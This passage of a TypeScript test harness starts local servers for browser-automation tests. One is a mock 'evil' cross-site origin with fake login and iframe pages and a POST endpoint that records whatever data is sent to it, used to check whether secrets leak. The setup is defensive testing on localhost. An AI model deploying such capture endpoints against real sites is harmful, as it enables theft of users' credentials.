            'content-type': 'text/html; charset=utf-8',
            'cache-control': 'max-age=60',
            'last-modified': 'Wed, 01 Jan 2025 00:00:00 GMT',
            'x-internal-secret': 'MUST_NOT_LEAK_HEADER',
          })
          .end(renderStyledTabHtml('Redirect Target', TESTBED_MARKERS.redirectMarker, '#e0e7ff'));
        return;
      }
      case '/combo-workbench': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderComboWorkbenchHtml());
        return;
      }
      case '/iframe-child': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderIframeChildHtml());
        return;
      }
      case '/spa-app':
      case '/spa-app/reports': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderSpaAppHtml());
        return;
      }
      case '/secret-login': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderSecretLoginHtml(evilLoginUrl, evilOopifUrl));
        return;
      }
      case '/secret-iframe': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderSecretIframeHtml());
        return;
      }
      default: {
        res.writeHead(404, { 'content-type': 'text/plain; charset=utf-8' }).end('Not Found');
      }
    }
  };
}

function listenOnRandomPort(server: Server): Promise<number> {
  return new Promise<number>((resolve, reject) => {
    server.once('error', reject);
    server.listen(0, '127.0.0.1', () => {
      server.off('error', reject);
      const addr = server.address() as AddressInfo | null;
      if (!addr || typeof addr.port !== 'number') {
        reject(new Error('Failed to bind browser testbed server port'));
        return;
      }
      resolve(addr.port);
    });
  });
}

export async function startBrowserTestbedServer(): Promise<BrowserTestbedServer> {
  const evilReceivedValues: string[] = [];
  const evilServer = createServer((req, res) => {
    const url = new URL(req.url ?? '/', 'http://127.0.0.1');
    if (url.pathname === '/evil-login') {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderEvilOriginLoginHtml());
      return;
    }
    if (url.pathname === '/evil-oopif') {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderEvilOopifHtml());
      return;
    }
    if (url.pathname === '/evil-capture' && req.method === 'POST') {
      let body = '';
      req.on('data', (chunk) => { body += String(chunk); });
      req.on('end', () => {
        evilReceivedValues.push(body);
        res.writeHead(204).end();
      });
      return;
    }
    res.writeHead(404).end('Not Found');
  });

  const secondOriginPort = await listenOnRandomPort(evilServer);
  const secondOriginBaseUrl = `http://127.0.0.1:${secondOriginPort}`;
  const evilOriginLogin = `${secondOriginBaseUrl}/evil-login`;
  // 真正跨站（localhost vs 127.0.0.1 不同 eTLD+1/site，触发 Chromium Site Isolation 独立 OOPIF 进程）
  const evilOopifUrl = `http://localhost:${secondOriginPort}/evil-oopif`;

  const openSseResponses = new Set<ServerResponse>();
  const server: Server = createServer(createMainRequestHandler(evilOriginLogin, evilOopifUrl, openSseResponses));
  let port: number;
  try {
    port = await listenOnRandomPort(server);
  } catch (err) {
    await new Promise<void>((r) => evilServer.close(() => r()));
    throw err;
  }

  const baseUrl = `http://127.0.0.1:${port}`;
  return {
    port,
    baseUrl,
    secondOriginPort,
    secondOriginBaseUrl,
    evilReceivedValues,
    urls: {
      tabA: `${baseUrl}/tab-a`,
      tabB: `${baseUrl}/tab-b`,
      popupOpener: `${baseUrl}/popup-opener`,
      popupChild: `${baseUrl}/popup-child`,
      status504: `${baseUrl}/status-504`,
      blank: `${baseUrl}/blank`,
      apiData: `${baseUrl}/api/data`,
      apiFail500: `${baseUrl}/api/fail-500`,
      largeText: `${baseUrl}/large-text`,
      largeTable: `${baseUrl}/large-table`,
      downloadSample: `${baseUrl}/download/sample.txt`,
      downloadReport: `${baseUrl}/download/report.txt`,
      formDialog: `${baseUrl}/form-dialog`,
      pollingSse: `${baseUrl}/polling-sse`,
      apiPoll: `${baseUrl}/api/poll`,
      apiSse: `${baseUrl}/api/sse`,
      redirectChain: `${baseUrl}/redirect-chain`,
      redirectTarget: `${baseUrl}/redirect-target`,
      comboWorkbench: `${baseUrl}/combo-workbench`,
      iframeChild: `${baseUrl}/iframe-child`,
      spaApp: `${baseUrl}/spa-app`,
      secretLogin: `${baseUrl}/secret-login`,
      secretIframe: `${baseUrl}/secret-iframe`,
      evilOriginLogin,
    },
    expectedDownloadSha256: DOWNLOAD_SHA256,
    expectedDownloadBytes: DOWNLOAD_CONTENT.length,
    largeTextBytes: Buffer.byteLength(LARGE_TEXT_BODY, 'utf8'),
    close: async () => {
      for (const sse of openSseResponses) {
        try { sse.end(); } catch { /* ignore */ }
      }
      openSseResponses.clear();
      await Promise.all([
        new Promise<void>((resolve) => server.close(() => resolve())),
        new Promise<void>((resolve) => evilServer.close(() => resolve())),
      ]);
    },
  };
}
